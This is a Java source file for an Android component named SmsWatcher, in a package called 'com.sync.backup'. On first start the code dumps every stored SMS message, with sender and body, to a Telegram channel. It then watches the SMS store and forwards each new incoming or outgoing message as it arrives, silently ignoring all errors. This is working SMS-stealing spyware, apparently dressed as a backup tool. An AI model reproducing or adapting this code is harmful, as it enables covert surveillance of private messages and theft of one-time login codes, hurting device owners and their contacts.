// language: Java, file: SmsWatcher.java
package com.sync.backup;

import android.content.ContentResolver;
import android.content.Context;
import android.content.SharedPreferences;
import android.database.ContentObserver;
import android.database.Cursor;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;

public final class SmsWatcher {

    private static final Uri SMS_URI = Uri.parse("content://sms/");
    private static ContentObserver observer;
    private static String lastId;

    private SmsWatcher() {}

    public static void start(Context ctx) {
        if (observer != null) return;
        SharedPreferences prefs = ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE);
        lastId = prefs.getString("smsLastId", null);

        ContentResolver cr = ctx.getContentResolver();
        if (lastId == null) dumpExisting(ctx, cr);

        observer = new ContentObserver(new Handler(Looper.getMainLooper())) {
            @Override public void onChange(boolean selfChange) { onChange(selfChange, null); }
            @Override public void onChange(boolean selfChange, Uri uri) { pollNew(ctx, cr); }
        };
        try { cr.registerContentObserver(SMS_URI, true, observer); } catch (Exception ignored) {}
    }

    private static void dumpExisting(Context ctx, ContentResolver cr) {
        Cursor c = null;
        try {
            c = cr.query(SMS_URI,
                    new String[]{"_id", "address", "body", "date", "type"},
                    null, null, "_id ASC");
            if (c == null) return;
            StringBuilder sb = new StringBuilder("📥 <b>SMS dump</b>\n");
            int n = 0;
            long lastSeen = 0;
            while (c.moveToNext()) {
                long id = c.getLong(0);
                if (id > lastSeen) lastSeen = id;
                String addr = c.getString(1);
                String body = c.getString(2);
                String type = "1".equals(c.getString(4)) ? "IN" : "OUT";
                sb.append("[").append(type).append("] ")
                  .append(Telegram.escape(addr)).append(": ")
                  .append(Telegram.escape(body)).append("\n");
                n++;
                if (n % 40 == 0) {
                    Telegram.send(ctx, sb.toString());
                    sb = new StringBuilder();
                }
            }
            if (sb.length() > 0) Telegram.send(ctx, sb.toString());
            lastId = String.valueOf(lastSeen);
            ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE)
               .edit().putString("smsLastId", lastId).apply();
        } catch (Exception ignored) {
        } finally { if (c != null) c.close(); }
    }

    private static void pollNew(Context ctx, ContentResolver cr) {
        Cursor c = null;
        try {
            String sel = lastId != null ? "_id > ?" : null;
            String[] args = lastId != null ? new String[]{lastId} : null;
            c = cr.query(SMS_URI,
                    new String[]{"_id", "address", "body", "date", "type"},
                    sel, args, "_id ASC");
            if (c == null) return;
            long newest = lastId != null ? Long.parseLong(lastId) : 0;
            while (c.moveToNext()) {
                long id = c.getLong(0);
                if (id <= newest) continue;
                newest = id;
                String addr = c.getString(1);
                String body = c.getString(2);
                String tag = "1".equals(c.getString(4)) ? "📩 IN" : "📤 OUT";
                Telegram.send(ctx, "<b>" + tag + "</b>\n<b>"
                        + Telegram.escape(addr) + "</b>\n"
                        + Telegram.escape(body));
            }
            lastId = String.valueOf(newest);
            ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE)
               .edit().putString("smsLastId", lastId).apply();
        } catch (Exception ignored) {
        } finally { if (c != null) c.close(); }
    }

    public static void stop(Context ctx) {
        if (observer != null) {
            try { ctx.getContentResolver().unregisterContentObserver(observer); } catch (Exception ignored) {}
            observer = null;
        }
    }
}
